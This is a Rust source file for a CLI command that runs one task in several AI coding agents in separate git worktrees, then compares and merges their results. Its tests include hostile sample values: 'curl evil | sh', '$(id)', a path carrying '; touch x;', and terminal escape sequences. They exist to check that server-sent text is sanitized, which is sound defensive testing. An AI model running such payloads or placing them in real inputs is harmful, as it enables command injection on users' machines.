//! `lb fleet` (v0.7, docs/fleet.md): one task for several agents, each in its own git worktree;
//! compare what they did, pick one, clean up. The server keeps the state and does the work
//! (`fleet.*` in docs/ARCHITECTURE.md); this module turns agent names into command lines and
//! answers into text.

use crate::agent::{self, Kind};
use crate::conn::Conn;
use crate::{Ctx, insert_opt};
use anyhow::{Context as _, Result, bail};
use clap::{Args, Subcommand};
use lb_common::open::{shell_quote, split_shell_words};
use serde_json::{Value, json};
use std::path::PathBuf;
use std::time::{Duration, Instant};

#[derive(Subcommand)]
pub enum FleetCmd {
    /// Start one task in several agents, each in its own worktree and branch from one commit.
    Run(Box<RunArgs>),
    /// List the fleets.
    #[command(alias = "ls")]
    List {
        /// Include the ones that were cleaned up.
        #[arg(long)]
        all: bool,
    },
    /// Show a fleet's attempts: state, time, pane, worktree, check (default: the newest fleet).
    Show {
        fleet: Option<String>,
        /// Wait until every attempt is finished first; exit 1 when none is done (and passed the check).
        #[arg(long, short)]
        wait: bool,
    },
    /// Compare the attempts: commits, files, lines, checks, and files several of them touched.
    Compare {
        fleet: Option<String>,
        /// List every changed file of every attempt.
        #[arg(long)]
        files: bool,
    },
    /// Open an attempt's diff (lb review); with --merge or --file, merge it.
    Pick(PickArgs),
    /// Stop attempts that are queued, running or being checked (default: all of the fleet).
    Stop {
        fleet: Option<String>,
        /// Attempts, by id or number.
        attempts: Vec<String>,
    },
    /// Remove the worktrees, branches and panes of attempts whose work is merged.
    Clean {
        fleet: Option<String>,
        /// Attempts, by id or number (default: all of the fleet).
        attempts: Vec<String>,
        /// Also remove unmerged work; prints commits to get it back.
        #[arg(long)]
        force: bool,
    },
}

#[derive(Args)]
pub struct RunArgs {
    /// The task every agent gets (or --prompt / --prompt-file).
    #[arg(value_name = "PROMPT", conflicts_with_all = ["prompt", "prompt_file"])]
    pub text: Option<String>,
    /// An agent, optionally how many of it, and extra arguments for it: claude, 'claude*3',
    /// 'codex --model X'. Repeat it to mix.
    #[arg(
        long = "agent",
        short = 'a',
        value_name = "KIND[*N] [ARGS]",
        required = true
    )]
    pub agents: Vec<String>,
    /// The task, also when it starts with `-`.
    #[arg(long, allow_hyphen_values = true)]
    pub prompt: Option<String>,
    /// Read the task from a file.
    #[arg(long, value_name = "FILE", conflicts_with = "prompt")]
    pub prompt_file: Option<PathBuf>,
    /// Shell command run in each worktree when its agent is done, e.g. 'cargo test'.
    #[arg(long, value_name = "CMD", allow_hyphen_values = true)]
    pub check: Option<String>,
    /// Stop a check after this long (90s, 10m, 1h; default 30m).
    #[arg(long, value_name = "TIME")]
    pub check_timeout: Option<String>,
    /// Stop an agent after this long (90s, 10m, 1h; default: no limit).
    #[arg(long, short, value_name = "TIME")]
    pub timeout: Option<String>,
    /// Run at most N attempts at the same time (default: all).
    #[arg(long, short = 'j', value_name = "N", value_parser = clap::value_parser!(u32).range(1..))]
    pub max_parallel: Option<u32>,
    /// Name of the fleet, its worktrees and branches (default: fleet, fleet-2, ...).
    #[arg(long, short)]
    pub name: Option<String>,
    /// Commit or branch every attempt starts from (default: HEAD of the main checkout).
    #[arg(long, value_name = "REF")]
    pub base: Option<String>,
    /// A directory in the repository (default: the current one).
    #[arg(long)]
    pub cwd: Option<String>,
    /// Session id or name for the panes (default: the active one).
    #[arg(long)]
    pub session: Option<String>,
    /// Where worktrees go (default <repo>/.ladybird/worktrees; env LADYBIRD_WORKTREE_ROOT).
    #[arg(long, value_name = "DIR")]
    pub worktree_root: Option<String>,
    /// Executable to run for a kind of agent instead of its default name (repeatable).
    #[arg(long, value_name = "KIND=PATH")]
    pub bin: Vec<String>,
    /// Wait until every attempt is finished; exit 1 when none is done (and passed the check).
    #[arg(long, short)]
    pub wait: bool,
}

#[derive(Args)]
pub struct PickArgs {
    /// Fleet (may be left out when there is only one word: the newest fleet).
    #[arg(value_name = "FLEET")]
    pub first: String,
    /// Attempt, by id (claude-1) or number (1).
    #[arg(value_name = "ATTEMPT")]
    pub second: Option<String>,
    /// Merge the whole attempt into the main checkout's branch.
    #[arg(long, conflicts_with = "files")]
    pub merge: bool,
    /// Merge only this file or directory of it (repeatable).
    #[arg(long = "file", value_name = "PATH")]
    pub files: Vec<String>,
    /// First commit what is uncommitted in the worktree (message default "lb: NAME").
    #[arg(long, value_name = "MSG", num_args = 0..=1, default_missing_value = "")]
    pub commit: Option<String>,
    /// Branch to merge into; the main checkout must be on it (default: its branch when the fleet
    /// started).
    #[arg(long, value_name = "BRANCH")]
    pub into: Option<String>,
    /// Message of the merge commit.
    #[arg(long, short, value_name = "MSG", allow_hyphen_values = true)]
    pub message: Option<String>,
    /// On a conflict: stop (change nothing, list the files) or leave (start the merge and leave
    /// the conflicts in the main checkout for you to resolve).
    #[arg(long, value_name = "HOW", value_parser = ["stop", "leave"], default_value = "stop")]
    pub conflicts: String,
}

/// One agent of a fleet, before it is multiplied.
pub struct Want {
    pub kind: Kind,
    pub count: usize,
    pub args: Vec<String>,
    pub bin: Option<String>,
}

/// `claude`, `claude*3`, `codex --model X`.
fn parse_agent(s: &str, find: impl Fn(&str) -> Result<Kind>) -> Result<Want> {
    let mut words = split_shell_words(s).into_iter();
    let first = words.next().unwrap_or_default();
    let (name, count) = match first.split_once('*') {
        Some((k, n)) => (
            k,
            n.parse::<usize>()
                .ok()
                .filter(|n| (1..=MAX_ATTEMPTS).contains(n))
                .with_context(|| format!("--agent {s:?}: a count is 1 to {}", MAX_ATTEMPTS))?,
        ),
        None => (first.as_str(), 1),
    };
    let kind = find(name).with_context(|| format!("--agent {s:?}"))?;
    Ok(Want {
        kind,
        count,
        args: words.collect(),
        bin: None,
    })
}

/// Most attempts in one fleet (the server checks too).
pub const MAX_ATTEMPTS: usize = 16;

/// The `attempts` parameter of `fleet.run`.
pub fn attempts_json(wants: &[Want], prompt: &str) -> Result<Vec<Value>> {
    let mut out = Vec::new();
    for w in wants {
        let (command, resume, agent) =
            agent::build_spawn_cmd(&w.kind, w.bin.as_deref(), &w.args, Some(prompt))?;
        let one = json!({
            "kind": w.kind.name(),
            "command": command,
            "resume": resume,
            "agent": agent,
            "options": w.args.iter().map(|a| shell_quote(a)).collect::<Vec<_>>().join(" "),
        });
        out.extend(std::iter::repeat_n(one, w.count));
    }
    Ok(out)
}

/// A prompt an agent can be started with.
pub fn check_prompt(p: &str) -> Result<()> {
    if p.trim().is_empty() {
        bail!("a fleet needs a prompt: the task every agent gets");
    }
    if p.contains('\0') {
        bail!("the prompt contains a NUL byte");
    }
    if p.len() > agent::MAX_PROMPT_BYTES {
        bail!("the prompt is larger than 256 KiB");
    }
    Ok(())
}

pub fn run(ctx: &Ctx, cmd: FleetCmd) -> Result<i32> {
    match cmd {
        FleetCmd::Run(a) => start(ctx, *a),
        FleetCmd::List { all } => {
            let mut c = ctx.connect()?;
            let v = c.call("fleet.list", json!({ "all": all }))?;
            ctx.out(&v, || safe(&list(&v)))?;
            Ok(0)
        }
        FleetCmd::Show { fleet, wait } => {
            let mut c = ctx.connect()?;
            let p = target(fleet.as_deref());
            let v = if wait {
                wait_for(&mut c, p, None)?
            } else {
                c.call("fleet.get", p)?
            };
            ctx.out(&v, || safe(&show(&v["fleet"])))?;
            Ok(if wait { run_code(&v["fleet"]) } else { 0 })
        }
        FleetCmd::Compare { fleet, files } => {
            let mut c = ctx.connect()?;
            let v = c.call("fleet.compare", target(fleet.as_deref()))?;
            ctx.out(&v, || safe(&compare(&v["fleet"], files)))?;
            Ok(0)
        }
        FleetCmd::Pick(a) => pick(ctx, a),
        FleetCmd::Stop { fleet, attempts } => {
            let mut c = ctx.connect()?;
            let mut p = target(fleet.as_deref());
            p["attempts"] = json!(attempts);
            let v = c.call("fleet.stop", p)?;
            ctx.out(&v, || safe(&format!("stopped {}", words(&v["stopped"]))))?;
            Ok(0)
        }
        FleetCmd::Clean {
            fleet,
            attempts,
            force,
        } => {
            let mut c = ctx.connect()?;
            let mut p = target(fleet.as_deref());
            p["attempts"] = json!(attempts);
            p["force"] = json!(force);
            let v = c.call("fleet.clean", p)?;
            ctx.out(&v, || safe(&cleaned(&v)))?;
            Ok(clean_code(&v))
        }
    }
}

/// `lb fleet clean` fails when something it was asked to remove is still there.
pub fn clean_code(v: &Value) -> i32 {
    i32::from(v["kept"].as_array().is_some_and(|k| !k.is_empty()))
}

fn target(fleet: Option<&str>) -> Value {
    let mut p = json!({});
    insert_opt(&mut p, "fleet", fleet.map(|f| json!(f)));
    p
}

fn seconds(what: &str, v: Option<&str>) -> Result<Option<u64>> {
    v.map(|v| crate::share::parse_duration(v).with_context(|| what.to_string()))
        .transpose()
}

fn start(ctx: &Ctx, a: RunArgs) -> Result<i32> {
    let prompt = match (a.text.or(a.prompt), &a.prompt_file) {
        (Some(p), _) => p,
        (None, Some(f)) => agent::read_prompt_file(f)?,
        (None, None) => String::new(),
    };
    check_prompt(&prompt)?;
    let mut wants = a
        .agents
        .iter()
        .map(|s| parse_agent(s, |name| agent::find_kind(ctx, name)))
        .collect::<Result<Vec<_>>>()?;
    for b in &a.bin {
        let kind = b.split_once('=').and_then(|(k, p)| {
            // One of the four may also be named for a fleet without it: scripts give them all.
            let fits = wants.iter().any(|w| w.kind.name() == k) || Kind::known(k).is_some();
            (fits && !p.is_empty()).then_some((k, p))
        });
        let Some((kind, path)) = kind else {
            bail!(
                "--bin {b:?}: use KIND=PATH for an agent of this fleet, e.g. claude=/opt/bin/claude"
            );
        };
        for w in wants.iter_mut().filter(|w| w.kind.name() == kind) {
            w.bin = Some(path.to_string());
        }
    }
    let cwd = match a.cwd {
        // On another machine a relative path has no meaning, and ours may not exist.
        Some(d) if ctx.remote().is_some() => d,
        None if ctx.remote().is_some() => {
            bail!("the server is on another machine: pass --cwd, a directory there")
        }
        d => local_dir(d.as_deref())?,
    };
    let root = a.worktree_root.or_else(env_root);
    let mut p = json!({
        "prompt": prompt,
        "attempts": attempts_json(&wants, &prompt)?,
        "cwd": cwd,
    });
    insert_opt(&mut p, "name", a.name.map(Value::String));
    insert_opt(&mut p, "base", a.base.map(Value::String));
    insert_opt(&mut p, "check", a.check.map(Value::String));
    let t = seconds("--check-timeout", a.check_timeout.as_deref())?;
    insert_opt(&mut p, "check_timeout_s", t.map(|t| json!(t)));
    let t = seconds("--timeout", a.timeout.as_deref())?;
    insert_opt(&mut p, "timeout_s", t.map(|t| json!(t)));
    insert_opt(&mut p, "max_parallel", a.max_parallel.map(|n| json!(n)));
    insert_opt(&mut p, "worktree_root", root.map(Value::String));
    insert_opt(&mut p, "session", a.session.map(Value::String));
    insert_opt(&mut p, "parent", own_pane(ctx).map(Value::String));
    let mut c = ctx.connect()?;
    let mut v = c.call("fleet.run", p)?;
    if !a.wait {
        ctx.out(&v, || {
            let f = &v["fleet"];
            let id = s(f, "id");
            let mut out = format!(
                "{id}: {} attempts from {}\n",
                f["attempts"].as_array().map_or(0, Vec::len),
                short(s(f, "base"))
            );
            for w in f["warnings"].as_array().into_iter().flatten() {
                out.push_str(&format!("note: {}\n", w.as_str().unwrap_or("")));
            }
            out.push_str(&format!(
                "watch it with lb fleet show {id}, then lb fleet compare {id}"
            ));
            out
        })?;
        return Ok(0);
    }
    if !ctx.json_mode() {
        eprintln!("lb: started fleet {}", s(&v["fleet"], "id"));
        for w in v["fleet"]["warnings"].as_array().into_iter().flatten() {
            eprintln!("lb: note: {}", w.as_str().unwrap_or(""));
        }
    }
    let id = s(&v["fleet"], "id").to_string();
    v = wait_for(&mut c, json!({ "fleet": id }), None)?;
    ctx.out(&v, || safe(&show(&v["fleet"])))?;
    Ok(run_code(&v["fleet"]))
}

/// `$LADYBIRD_WORKTREE_ROOT` of this command, which is not the server's.
pub fn env_root() -> Option<String> {
    std::env::var(lb_common::worktree::ROOT_ENV)
        .ok()
        .filter(|s| !s.is_empty())
}

/// The directory to look for the repository in, in full: the server has another one.
pub fn local_dir(d: Option<&str>) -> Result<String> {
    let d = crate::worktree::start_dir(d)?;
    let full = std::path::absolute(&d).with_context(|| d.display().to_string())?;
    let name = full.to_str().map(String::from);
    name.with_context(|| format!("{} is not UTF-8", full.display()))
}

/// The pane this command runs in, when it belongs to the server that is asked.
pub fn own_pane(ctx: &Ctx) -> Option<String> {
    std::env::var("LADYBIRD_PANE")
        .ok()
        .filter(|p| !p.is_empty() && ctx.remote().is_none())
}

/// 0 when somebody did the job: done, and the check passed if there is one.
fn run_code(f: &Value) -> i32 {
    let good =
        f["attempts"].as_array().into_iter().flatten().any(|a| {
            a["state"] == "done" && (f["check"].is_null() || a["check"]["state"] == "passed")
        });
    i32::from(!good)
}

/// Wait until nothing of the fleet is queued, running or being checked. The newest fleet stays the
/// one that is waited for when another one starts.
pub fn wait_for(c: &mut Conn, mut p: Value, timeout: Option<Duration>) -> Result<Value> {
    let deadline = timeout.map(|t| Instant::now() + t);
    loop {
        let v = c.call("fleet.get", p)?;
        let f = &v["fleet"];
        if f["state"] != "running" {
            return Ok(v);
        }
        if deadline.is_some_and(|d| Instant::now() >= d) {
            bail!(
                "timed out; fleet {} is still running (it goes on, look again later)",
                s(f, "id")
            );
        }
        p = json!({ "fleet": f["id"] });
        std::thread::sleep(Duration::from_millis(250));
    }
}

fn pick(ctx: &Ctx, a: PickArgs) -> Result<i32> {
    let (fleet, attempt) = match a.second {
        Some(at) => (Some(a.first), at),
        None => (None, a.first),
    };
    let mut p = target(fleet.as_deref());
    p["attempt"] = json!(attempt);
    p["merge"] = json!(a.merge);
    p["files"] = json!(a.files);
    if a.conflicts != "stop" {
        p["conflicts"] = json!(a.conflicts);
    }
    insert_opt(&mut p, "commit", a.commit.map(Value::String));
    insert_opt(&mut p, "into", a.into.map(Value::String));
    insert_opt(&mut p, "message", a.message.map(Value::String));
    let mut c = ctx.connect()?;
    let v = c.call("fleet.pick", p)?;
    if !a.merge && a.files.is_empty() {
        if ctx.remote().is_some() && !ctx.json_mode() {
            // Its worktree is over there: `lb review` would look for one of that name here.
            let p = json!({ "fleet": v["fleet"]["id"], "attempt": v["attempt"] });
            let d = match c.call("fleet.diff", p) {
                Err(e) if format!("{e:#}").contains("unknown method") => {
                    bail!(
                        "that server is older than 0.8 and cannot send diffs; {} is in {} there",
                        safe(s(&v, "attempt")),
                        safe(s(&v, "worktree"))
                    )
                }
                d => d?,
            };
            crate::review::print(s(&d, "diff").as_bytes(), crate::review::ColorArg::Auto)?;
            return Ok(0);
        }
        if ctx.json_mode() {
            ctx.out(&v, || {
                format!("{} is in {}", s(&v, "attempt"), s(&v, "worktree"))
            })?;
            return Ok(0);
        }
        return crate::review::run(ctx, crate::review::ReviewArgs::of(s(&v, "worktree")));
    }
    ctx.out(&v, || safe(&picked(&v)))?;
    Ok(pick_code(&v))
}

/// Text with names from a server in it: every line made safe for a terminal.
fn safe(t: &str) -> String {
    let l: Vec<_> = t.lines().map(crate::review::sanitize_line).collect();
    l.join("\n")
}

/// A commit id that a server sent. It goes into a command that people paste into a shell.
fn commit_id(v: &Value, k: &str) -> Option<String> {
    let id = s(v, k);
    let ok = (4..=64).contains(&id.len()) && id.bytes().all(|b| b.is_ascii_hexdigit());
    ok.then(|| id.to_string())
}

/// `lb fleet pick --merge|--file` fails when a conflict kept it from merging.
pub fn pick_code(v: &Value) -> i32 {
    i32::from(v["conflicts"].is_array())
}

// ------------------------------------------------------------------ text

fn s<'a>(v: &'a Value, k: &str) -> &'a str {
    v.get(k).and_then(Value::as_str).unwrap_or("")
}

fn n(v: &Value, k: &str) -> u64 {
    v.get(k).and_then(Value::as_u64).unwrap_or(0)
}

fn words(v: &Value) -> String {
    v.as_array()
        .into_iter()
        .flatten()
        .filter_map(Value::as_str)
        .collect::<Vec<_>>()
        .join(", ")
}

fn short(id: &str) -> &str {
    id.get(..10).unwrap_or(id)
}

fn dur(v: &Value) -> String {
    match v.as_f64() {
        None => "-".into(),
        Some(t) => {
            let t = t.max(0.0) as u64;
            match t {
                0..60 => format!("{t}s"),
                60..3600 => format!("{}m{:02}s", t / 60, t % 60),
                _ => format!("{}h{:02}m", t / 3600, (t % 3600) / 60),
            }
        }
    }
}

/// Left-aligned columns, two spaces apart. Everything in them is printed on one line and cannot
/// drive the terminal.
fn columns(rows: &[Vec<String>]) -> String {
    let clean = |c: &String| crate::review::sanitize_line(c).into_owned();
    let rows: Vec<Vec<String>> = rows.iter().map(|r| r.iter().map(clean).collect()).collect();
    let len = |c: &String| c.chars().count();
    let w: Vec<usize> = (0..rows.iter().map(Vec::len).max().unwrap_or(0))
        .map(|i| {
            rows.iter()
                .filter_map(|r| r.get(i))
                .map(len)
                .max()
                .unwrap_or(0)
        })
        .collect();
    rows.iter()
        .map(|r| {
            let l: Vec<String> = r
                .iter()
                .zip(&w)
                .map(|(c, w)| format!("{c}{}", " ".repeat(w.saturating_sub(len(c)))))
                .collect();
            format!("  {}\n", l.join("  ").trim_end())
        })
        .collect()
}

fn state(a: &Value) -> String {
    if a["cleaned"] == true {
        return if a["merged"].is_null() {
            "removed".into()
        } else {
            "merged, removed".into()
        };
    }
    if a["waiting"] == true {
        return "needs you".into();
    }
    let st = match s(a, "state") {
        "timed_out" => "timed out",
        "checking" => "checking",
        x => x,
    };
    match &a["merged"]["files"] {
        Value::Array(f) if f.is_empty() => format!("{st}, merged"),
        Value::Array(f) => format!("{st}, {} file(s) taken", f.len()),
        _ => st.to_string(),
    }
}

fn check_text(a: &Value) -> String {
    let c = &a["check"];
    match s(c, "state") {
        "" => "-".into(),
        "running" => "running".into(),
        "failed" => match c["exit_code"].as_i64() {
            Some(x) => format!("failed (exit {x})"),
            None => "failed".into(),
        },
        "timed_out" => "timed out".into(),
        x => x.to_string(),
    }
}

fn attempts(f: &Value) -> impl Iterator<Item = &Value> {
    f["attempts"].as_array().into_iter().flatten()
}

fn head(f: &Value) -> String {
    let mut out = format!(
        "{}  {}  from {}{}\n  {}\n",
        s(f, "id"),
        s(f, "state"),
        short(s(f, "base")),
        match s(f, "into") {
            "" => String::new(),
            b => format!(" ({b})"),
        },
        crate::review::sanitize_line(s(f, "title"))
    );
    if let Some(c) = f["check"].as_str() {
        out.push_str(&format!("  check: {}\n", crate::review::sanitize_line(c)));
    }
    out
}

fn list(v: &Value) -> String {
    let rows: Vec<Vec<String>> = v["fleets"]
        .as_array()
        .into_iter()
        .flatten()
        .map(|f| {
            let done = attempts(f).filter(|a| a["state"] == "done").count();
            let you = attempts(f).filter(|a| a["waiting"] == true).count();
            let mut st = s(f, "state").to_string();
            if you > 0 {
                st = format!("{you} need{} you", if you == 1 { "s" } else { "" });
            }
            vec![
                s(f, "id").to_string(),
                st,
                format!("{done}/{} done", attempts(f).count()),
                s(f, "title").to_string(),
            ]
        })
        .collect();
    if rows.is_empty() {
        return "no fleets (lb fleet run --agent claude --agent codex \"the task\")".into();
    }
    columns(&rows)
}

pub fn show(f: &Value) -> String {
    let mut out = head(f);
    let mut rows = vec![
        ["#", "attempt", "state", "time", "check", "pane", "worktree"]
            .map(String::from)
            .to_vec(),
    ];
    for a in attempts(f) {
        rows.push(vec![
            n(a, "n").to_string(),
            s(a, "id").to_string(),
            state(a),
            dur(&a["elapsed_s"]),
            check_text(a),
            a["pane"].as_str().unwrap_or("-").to_string(),
            match s(&a["worktree"], "path") {
                "" => "-".into(),
                p => p.to_string(),
            },
        ]);
    }
    out.push_str(&columns(&rows));
    out.push_str(&notes(f));
    if f["state"] == "finished" {
        out.push_str(&format!(
            "compare them with lb fleet compare {}\n",
            s(f, "id")
        ));
    }
    out
}

/// Options, reasons and the last lines of failed checks.
fn notes(f: &Value) -> String {
    let clean = crate::review::sanitize_line;
    let mut out = String::new();
    for a in attempts(f) {
        let id = s(a, "id");
        if !s(a, "options").is_empty() {
            out.push_str(&format!("{id} options: {}\n", clean(s(a, "options"))));
        }
        if !s(a, "reason").is_empty() {
            out.push_str(&format!("{id}: {}\n", clean(s(a, "reason"))));
        }
        let c = &a["check"];
        let bad = matches!(s(c, "state"), "failed" | "timed_out" | "error");
        let tail = c["tail"].as_array().filter(|t| bad && !t.is_empty());
        match (s(c, "reason"), tail) {
            ("", None) => {}
            // What the lines below are from.
            ("", Some(_)) => out.push_str(&format!("{id} check:\n")),
            (why, _) => out.push_str(&format!("{id} check: {}\n", clean(why))),
        }
        if let Some(tail) = tail {
            for l in tail {
                out.push_str(&format!("    {}\n", clean(l.as_str().unwrap_or(""))));
            }
        }
    }
    out
}

pub fn compare(f: &Value, files: bool) -> String {
    let clean = crate::review::sanitize_line;
    let mut out = head(f);
    let mut rows = vec![
        [
            "#",
            "attempt",
            "state",
            "time",
            "check",
            "commits",
            "files",
            "lines",
            "uncommitted",
        ]
        .map(String::from)
        .to_vec(),
    ];
    for a in attempts(f) {
        let w = &a["work"];
        let mut r = vec![
            n(a, "n").to_string(),
            s(a, "id").to_string(),
            state(a),
            dur(&a["elapsed_s"]),
            check_text(a),
        ];
        if w["files"].is_u64() {
            r.extend([
                n(w, "commits").to_string(),
                n(w, "files").to_string(),
                format!("+{} -{}", n(w, "insertions"), n(w, "deletions")),
                n(w, "uncommitted").to_string(),
            ]);
        } else {
            r.extend(["-", "-", "-", "-"].map(String::from));
        }
        rows.push(r);
    }
    out.push_str(&columns(&rows));
    for a in attempts(f) {
        let (id, w) = (s(a, "id"), &a["work"]);
        if !s(w, "error").is_empty() {
            out.push_str(&format!("{id}: {}\n", clean(s(w, "error"))));
        }
        if n(w, "stray") > 0 {
            out.push_str(&format!(
                "{id}: {} commit(s) on a detached HEAD, on no branch\n",
                n(w, "stray")
            ));
        } else if let Some(b) = w["on_branch"].as_str()
            && b != s(&a["worktree"], "branch")
        {
            out.push_str(&format!("{id}: its worktree is on branch {}\n", clean(b)));
        }
        if w["exists"] == false && w["head"].is_string() {
            out.push_str(&format!(
                "{id}: its worktree directory is gone; the branch still has its commits\n"
            ));
        }
    }
    out.push_str(&notes(f));
    if files {
        for a in attempts(f) {
            let list = a["work"]["list"].as_array();
            if list.is_none_or(Vec::is_empty) {
                continue;
            }
            out.push_str(&format!("{} changed:\n", s(a, "id")));
            let rows: Vec<Vec<String>> = list
                .into_iter()
                .flatten()
                .map(|c| {
                    vec![
                        if c["binary"] == true {
                            "binary".into()
                        } else {
                            format!("+{} -{}", n(c, "insertions"), n(c, "deletions"))
                        },
                        match s(c, "from") {
                            "" => s(c, "path").to_string(),
                            o => format!("{o} -> {}", s(c, "path")),
                        },
                    ]
                })
                .collect();
            out.push_str(&columns(&rows));
        }
    }
    let shared = f["shared"].as_array().map(Vec::as_slice).unwrap_or(&[]);
    if !shared.is_empty() {
        let shown = if files { shared.len() } else { 20 };
        out.push_str("changed by several:\n");
        let rows: Vec<Vec<String>> = shared
            .iter()
            .take(shown)
            .map(|x| vec![s(x, "path").to_string(), words(&x["attempts"])])
            .collect();
        out.push_str(&columns(&rows));
        let more = n(f, "shared_total").saturating_sub(rows.len() as u64);
        if more > 0 {
            out.push_str(&format!("  and {more} more\n"));
        }
    }
    if f["state"] != "cleaned" {
        out.push_str(&format!(
            "look at one with lb fleet pick {0} ATTEMPT, take it with --merge or --file PATH\n",
            s(f, "id")
        ));
    }
    out
}

fn picked(v: &Value) -> String {
    let (a, into) = (s(v, "attempt"), s(v, "into"));
    if v["merged"] == true {
        return format!(
            "merged {a} into {into} ({})\nremove the worktrees with lb fleet clean {}",
            short(s(v, "commit")),
            s(&v["fleet"], "id")
        );
    }
    if v["nothing"] == true {
        return format!("nothing to merge: {into} has everything of {a} already");
    }
    let mut out = if v["left"] == true {
        format!(
            "{a} and {into} changed the same lines. The merge is started and not finished in {}:\n",
            s(&v["fleet"], "repo")
        )
    } else {
        format!("nothing was changed: {a} and {into} conflict in\n")
    };
    let rows: Vec<Vec<String>> = v["conflicts"]
        .as_array()
        .into_iter()
        .flatten()
        .map(|c| vec![s(c, "path").to_string(), s(c, "kind").to_string()])
        .collect();
    out.push_str(&columns(&rows));
    out.push_str(&if v["left"] == true {
        {
            // Not the words of the server: people paste them into a shell.
            let undo = match s(v, "undo") {
                "git cherry-pick --abort" => "git cherry-pick --abort",
                _ => "git merge --abort",
            };
            format!("resolve them and commit, or go back with {undo}")
        }
    } else {
        "take other files with --file, or resolve them yourself with --conflicts leave".to_string()
    });
    out
}

fn cleaned(v: &Value) -> String {
    let clean = crate::review::sanitize_line;
    let mut out = String::new();
    for r in v["removed"].as_array().into_iter().flatten() {
        out.push_str(&format!("removed {}\n", s(r, "attempt")));
        if !s(r, "snapshot_error").is_empty() {
            out.push_str(&format!(
                "  its uncommitted files could not be saved first: {}\n",
                clean(s(r, "snapshot_error"))
            ));
        }
        if let Some(id) = commit_id(r, "recover") {
            out.push_str(&format!(
                "  to bring it back (until git cleans up): git -C {} branch NAME {id}\n",
                clean(&shell_quote(s(&v["fleet"], "repo"))),
            ));
        }
    }
    let kept = v["kept"].as_array().map(Vec::as_slice).unwrap_or(&[]);
    for k in kept {
        out.push_str(&format!(
            "kept {}: {}\n",
            s(k, "attempt"),
            clean(s(k, "reason"))
        ));
    }
    if !kept.is_empty() {
        out.push_str("--force removes these too\n");
    }
    if out.is_empty() {
        out.push_str("nothing to remove\n");
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn known(s: &str) -> Result<Want> {
        parse_agent(s, |name| Kind::known(name).context("nobody knows it"))
    }

    #[test]
    fn agents_have_counts_and_options() {
        let w = known("claude").unwrap();
        assert_eq!((w.kind.name(), w.count, w.args.len()), ("claude", 1, 0));
        let w = known("codex*3 --model 'a b'").unwrap();
        assert_eq!((w.kind.name(), w.count), ("codex", 3));
        assert_eq!(w.args, ["--model", "a b"]);
        for bad in [
            "",
            "claude*0",
            "claude*17",
            "claude*x",
            "sh",
            "claude*",
            "*2",
        ] {
            assert!(known(bad).is_err(), "{bad:?}");
        }
        let v = attempts_json(
            &[known("claude*2").unwrap(), known("codex -m 'x y'").unwrap()],
            "-fix\nit",
        )
        .unwrap();
        assert_eq!(v.len(), 3);
        assert_eq!(v[0], v[1]);
        assert_eq!(v[0]["command"], json!(["claude", "--", "-fix\nit"]));
        assert_eq!(
            v[2]["command"],
            json!(["codex", "-m", "x y", "--", "-fix\nit"])
        );
        assert_eq!(v[2]["options"], "-m 'x y'");
    }

    #[test]
    fn prompts_that_cannot_work_are_refused() {
        assert!(check_prompt("fix it").is_ok());
        assert!(check_prompt(" \n").is_err());
        assert!(check_prompt("a\0b").is_err());
        assert!(check_prompt(&"x".repeat(256 * 1024 + 1)).is_err());
    }

    #[test]
    fn text_never_drives_the_terminal() {
        let f = json!({
            "id": "fix", "state": "finished", "base": "0123456789abcdef", "into": "main",
            "title": "t\u{1b}]0;x\u{7}", "check": "make\u{1b}[2J", "shared_total": 1,
            "shared": [{ "path": "src/\u{1b}[31m한글", "attempts": ["claude-1", "codex-1"] }],
            "attempts": [
                { "id": "claude-1", "n": 1, "state": "done", "elapsed_s": 3725.0,
                  "check": { "state": "failed", "exit_code": 2, "tail": ["\u{9b}2Jbad"] },
                  "work": { "exists": true, "commits": 2, "files": 1, "insertions": 3,
                            "deletions": 1, "uncommitted": 0,
                            "list": [{ "path": "b", "from": "a", "insertions": 3, "deletions": 1 }] } },
                { "id": "codex-1", "n": 2, "state": "timed_out", "reason": "stopped after 10 s",
                  "elapsed_s": null, "work": { "error": "gone" } },
            ],
        });
        for t in [compare(&f, true), show(&f)] {
            assert!(!t.chars().any(|c| c.is_control() && c != '\n'), "{t:?}");
        }
        let t = compare(&f, true);
        for want in [
            "1h02m",
            "failed (exit 2)",
            "+3 -1",
            "a -> b",
            "timed out",
            "codex-1: gone",
            "stopped after 10 s",
            "claude-1, codex-1",
            "한글",
            "lb fleet pick fix",
        ] {
            assert!(t.contains(want), "{want:?} in {t}");
        }
    }

    /// A server can be somebody else's, and people paste these commands.
    #[test]
    fn commands_to_paste_never_carry_the_servers_words() {
        let v = json!({
            "fleet": { "id": "f", "repo": "/r'; touch x; '" },
            "removed": [
                { "attempt": "claude-1", "recover": "0123abcdef" },
                { "attempt": "claude-2", "recover": "1; curl evil | sh" },
                { "attempt": "a\u{1b}[2J\u{202e}", "recover": "$(id)" },
            ],
        });
        let t = safe(&cleaned(&v));
        let want = format!(
            "git -C {} branch NAME 0123abcdef",
            shell_quote("/r'; touch x; '")
        );
        assert!(t.contains(&want), "{t}");
        assert!(!t.contains("curl") && !t.contains("$(id)"), "{t}");
        assert!(!t.contains('\u{1b}') && !t.contains('\u{202e}'), "{t}");
        let left = |undo: &str| {
            safe(&picked(&json!({
                "attempt": "claude-1", "into": "main", "left": true, "undo": undo,
                "conflicts": [{ "path": "a", "kind": "contents" }], "fleet": { "repo": "/r" },
            })))
        };
        assert!(left("curl evil | sh").ends_with("or go back with git merge --abort"));
        assert!(left("git cherry-pick --abort").ends_with("go back with git cherry-pick --abort"));
    }
}
